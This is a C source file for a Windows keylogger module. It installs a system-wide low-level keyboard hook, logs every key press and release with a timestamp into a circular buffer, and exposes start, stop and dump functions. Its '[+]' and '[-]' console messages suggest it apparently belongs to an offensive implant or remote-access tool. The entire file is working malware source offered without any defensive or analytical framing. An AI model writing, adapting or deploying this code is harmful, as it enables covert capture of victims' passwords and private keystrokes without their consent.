#include "keylogger.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <time.h>

static keylogger_t klog = {0};
static HHOOK keyboard_hook = NULL;

static const char *key_names[] = {
    "UNKNOWN",
    "LClick", "RClick", "CANCEL", "MClick", "XClick1", "XClick2",
    NULL, "BACKSPACE", "TAB",
    NULL, NULL, "CLEAR", "ENTER", NULL, NULL,
    "SHIFT", "CTRL", "ALT", "PAUSE", "CAPS",
    NULL, NULL, NULL, NULL, NULL, NULL,
    "ESC", NULL, NULL, NULL, NULL,
    "SPACE", "PAGEUP", "PAGEDOWN", "END", "HOME",
    "LEFT", "UP", "RIGHT", "DOWN",
    NULL, NULL, NULL, NULL,
    "PRINT", "PRTSC", "INSERT", "DELETE"
};

static void log_key(int vkey, const char *key_name, int is_press) {
    if (klog.pos >= MAX_LOG_SIZE - 100) {
        klog.pos = 0;  // Circular buffer
    }

    char timestamp[32];
    time_t now = time(NULL);
    struct tm *tm_info = localtime(&now);
    strftime(timestamp, sizeof(timestamp), "%H:%M:%S", tm_info);

    int len = snprintf(klog.log + klog.pos, MAX_LOG_SIZE - klog.pos,
        "[%s] %s (%d) %s\n",
        timestamp, key_name, vkey, is_press ? "DOWN" : "UP");

    if (len > 0) {
        klog.pos += len;
    }
}

static LRESULT CALLBACK keyboard_hook_proc(int code, WPARAM wparam, LPARAM lparam) {
    if (code == HC_ACTION) {
        KBDLLHOOKSTRUCT *kbhook = (KBDLLHOOKSTRUCT *)lparam;
        DWORD vkey = kbhook->vkCode;
        int is_press = (wparam == WM_KEYDOWN || wparam == WM_SYSKEYDOWN);

        const char *key_name = "?";
        if (vkey >= 'A' && vkey <= 'Z') {
            static char buf[2];
            buf[0] = (char)vkey;
            buf[1] = 0;
            key_name = buf;
        } else if (vkey >= '0' && vkey <= '9') {
            static char buf[2];
            buf[0] = (char)vkey;
            buf[1] = 0;
            key_name = buf;
        } else if (vkey < sizeof(key_names) / sizeof(key_names[0]) && key_names[vkey]) {
            key_name = key_names[vkey];
        }

        log_key(vkey, key_name, is_press);
    }

    return CallNextHookEx(keyboard_hook, code, wparam, lparam);
}

int keylogger_init(void) {
    memset(&klog, 0, sizeof(keylogger_t));
    printf("[*] Keylogger initialized\n");
    return 0;
}

int keylogger_start(void) {
    if (klog.running) {
        printf("[-] Keylogger already running\n");
        return -1;
    }

    keyboard_hook = SetWindowsHookExA(WH_KEYBOARD_LL, keyboard_hook_proc, NULL, 0);
    if (!keyboard_hook) {
        printf("[-] Failed to install keyboard hook\n");
        return -1;
    }

    klog.running = 1;
    printf("[+] Keylogger started\n");
    return 0;
}

int keylogger_stop(void) {
    if (!klog.running) {
        printf("[-] Keylogger not running\n");
        return -1;
    }

    if (keyboard_hook) {
        UnhookWindowsHookEx(keyboard_hook);
        keyboard_hook = NULL;
    }

    klog.running = 0;
    printf("[+] Keylogger stopped\n");
    return 0;
}

char *keylogger_dump(void) {
    if (klog.pos == 0) {
        char *empty = malloc(1);
        if (empty) empty[0] = 0;
        return empty;
    }

    char *dump = malloc(klog.pos + 1);
    if (dump) {
        memcpy(dump, klog.log, klog.pos);
        dump[klog.pos] = 0;
    }

    return dump;
}

void keylogger_cleanup(void) {
    keylogger_stop();
    memset(&klog, 0, sizeof(keylogger_t));
}

int keylogger_is_running(void) {
    return klog.running;
}
